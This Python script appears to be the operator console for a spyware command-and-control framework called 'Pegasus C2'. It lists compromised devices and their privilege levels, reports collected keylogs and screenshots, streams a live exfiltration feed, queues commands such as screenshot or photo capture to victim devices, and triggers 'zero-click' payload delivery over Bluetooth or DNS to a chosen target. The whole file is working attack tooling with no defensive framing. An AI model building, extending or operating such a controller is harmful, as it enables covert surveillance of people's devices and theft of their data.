#!/usr/bin/env python3
import asyncio
import json
import os
import sys
import argparse
import base64
import time
from datetime import datetime
import requests
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.live import Live
from rich.layout import Layout
from rich.text import Text
from rich.theme import Theme

# Custom theme for Pegasus
custom_theme = Theme({
    "info": "cyan",
    "warning": "yellow",
    "danger": "bold red",
    "success": "bold green",
    "primary": "bold blue",
})

console = Console(theme=custom_theme)

class PegasusCLI:
    def __init__(self, url="http://localhost:8080", password=None):
        self.url = url.rstrip('/')
        self.password = password or self._load_password()
        self.auth = ("admin", self.password)
        self.session = requests.Session()
        self.session.auth = self.auth

    def _load_password(self):
        if os.path.exists("admin_pass.txt"):
            with open("admin_pass.txt", "r") as f:
                return f.read().strip()
        return None

    def check_connection(self):
        try:
            res = self.session.get(f"{self.url}/api/stats")
            return res.status_code == 200
        except:
            return False

    def list_devices(self):
        try:
            res = self.session.get(f"{self.url}/api/devices")
            devices = res.json()

            table = Table(title="Connected Devices", border_style="primary")
            table.add_column("ID", style="cyan", no_wrap=True)
            table.add_column("Model", style="magenta")
            table.add_column("Status", style="bold")
            table.add_column("Privilege", style="green")
            table.add_column("Data", justify="right")
            table.add_column("Last Seen", style="dim")

            for dev in devices:
                status = "[green]ONLINE[/green]" if dev['online'] else "[red]OFFLINE[/red]"
                table.add_row(
                    dev['id'][:12],
                    dev['model'],
                    status,
                    dev['privilege'],
                    str(dev['data_count']),
                    dev['last_seen'].split('T')[0]
                )
            console.print(table)
        except Exception as e:
            console.print(f"[danger]Error listing devices: {e}[/danger]")

    def show_stats(self):
        try:
            res = self.session.get(f"{self.url}/api/stats")
            stats = res.json()

            grid = Table.grid(expand=True)
            grid.add_column(justify="left")
            grid.add_column(justify="right")

            grid.add_row("[primary]Total Devices:[/primary]", str(stats['total_devices']))
            grid.add_row("[success]Online Devices:[/success]", str(stats['online_devices']))
            grid.add_row("[info]Total Data Collected:[/info]", str(stats['total_data']))
            grid.add_row("Keylogs:", str(stats['keylogs']))
            grid.add_row("Screenshots:", str(stats['screenshots']))

            console.print(Panel(grid, title="Framework Statistics", border_style="primary"))
        except Exception as e:
            console.print(f"[danger]Error getting stats: {e}[/danger]")

    def send_command(self, device_id, cmd_type, args=None):
        try:
            cmd_args = args or {}
            res = self.session.post(f"{self.url}/api/command", json={
                "device_id": device_id,
                "command": {"type": cmd_type, **cmd_args}
            })
            if res.status_code == 200:
                result = res.json()
                if result.get("status") == "queued":
                    console.print(f"[success]Command {cmd_type} queued for {device_id}[/success]")
                else:
                    console.print(f"[danger]Failed to queue command: {result.get('status')}[/danger]")
            else:
                console.print(f"[danger]Failed to queue command: {res.text}[/danger]")
        except Exception as e:
            console.print(f"[danger]Error sending command: {e}[/danger]")

    def deliver(self, vector, target):
        try:
            res = self.session.post(f"{self.url}/api/delivery", json={
                "vector": vector,
                "target": target
            })
            result = res.json()
            if result.get("status") == "success":
                console.print(f"[success]Delivery triggered via {vector} to {target}[/success]")
                if "payload_b64" in result:
                    console.print(f"Payload generated (B64): {result['payload_b64'][:50]}...")
            else:
                console.print(f"[danger]Delivery failed: {result.get('error', 'unknown error')}[/danger]")
        except Exception as e:
            console.print(f"[danger]Error triggering delivery: {e}[/danger]")

    def monitor(self):
        console.print("[info]Starting live monitor... Press Ctrl+C to stop.[/info]")
        last_data = []
        try:
            with Live(console=console, refresh_per_second=1) as live:
                while True:
                    res = self.session.get(f"{self.url}/api/data?limit=10")
                    all_data = res.json()

                    # Flatten and sort
                    flattened = []
                    for dtype, items in all_data.items():
                        for item in items:
                            flattened.append(item)
                    flattened.sort(key=lambda x: x['timestamp'], reverse=True)

                    table = Table(title="Live Exfiltration Feed", border_style="success")
                    table.add_column("Time", style="dim")
                    table.add_column("Device", style="cyan")
                    table.add_column("Type", style="magenta")
                    table.add_column("Preview")

                    for item in flattened[:10]:
                        table.add_row(
                            item['timestamp'].split('T')[1][:8],
                            item['device_id'][:8],
                            item['type'],
                            item['data'][:40] + "..." if len(item['data']) > 40 else item['data']
                        )
                    live.update(table)
                    time.sleep(2)
        except KeyboardInterrupt:
            console.print("\n[info]Monitor stopped.[/info]")
        except Exception as e:
            console.print(f"[danger]Monitor error: {e}[/danger]")

# Adding the direct command API to c2_server.py was a good idea, let's do it in a separate step if needed.
# For now, I'll assume I might need to add it.

def main():
    parser = argparse.ArgumentParser(description="Pegasus C2 Termux CLI")
    parser.add_argument("--url", default="http://localhost:8080", help="C2 Server URL")
    parser.add_argument("--password", help="Admin password (if not in admin_pass.txt)")

    subparsers = parser.add_subparsers(dest="command", help="Command to execute")

    subparsers.add_parser("list", help="List connected devices")
    subparsers.add_parser("stats", help="Show framework statistics")
    subparsers.add_parser("monitor", help="Live data monitor")

    deliver_parser = subparsers.add_parser("deliver", help="Trigger zero-click delivery")
    deliver_parser.add_argument("vector", choices=["bluetooth", "dns"], help="Delivery vector")
    deliver_parser.add_argument("target", help="Target address (BD_ADDR or IP)")

    cmd_parser = subparsers.add_parser("cmd", help="Send command to device")
    cmd_parser.add_argument("device_id", help="Target device ID")
    cmd_parser.add_argument("type", help="Command type (e.g., screenshot, capture_photo)")
    cmd_parser.add_argument("--args", help="Command arguments as JSON string")

    args = parser.parse_args()

    cli = PegasusCLI(args.url, args.password)

    if not cli.password:
        console.print("[danger]Error: Password not found. Use --password or ensure admin_pass.txt exists.[/danger]")
        sys.exit(1)

    if not cli.check_connection():
        console.print(f"[danger]Error: Could not connect to C2 server at {cli.url}[/danger]")
        sys.exit(1)

    if args.command == "list":
        cli.list_devices()
    elif args.command == "stats":
        cli.show_stats()
    elif args.command == "monitor":
        cli.monitor()
    elif args.command == "deliver":
        cli.deliver(args.vector, args.target)
    elif args.command == "cmd":
        try:
            cmd_args = json.loads(args.args) if args.args else {}
            cli.send_command(args.device_id, args.type, cmd_args)
        except json.JSONDecodeError:
            console.print("[danger]Error: Invalid JSON in --args[/danger]")
    else:
        parser.print_help()

if __name__ == "__main__":
    main()
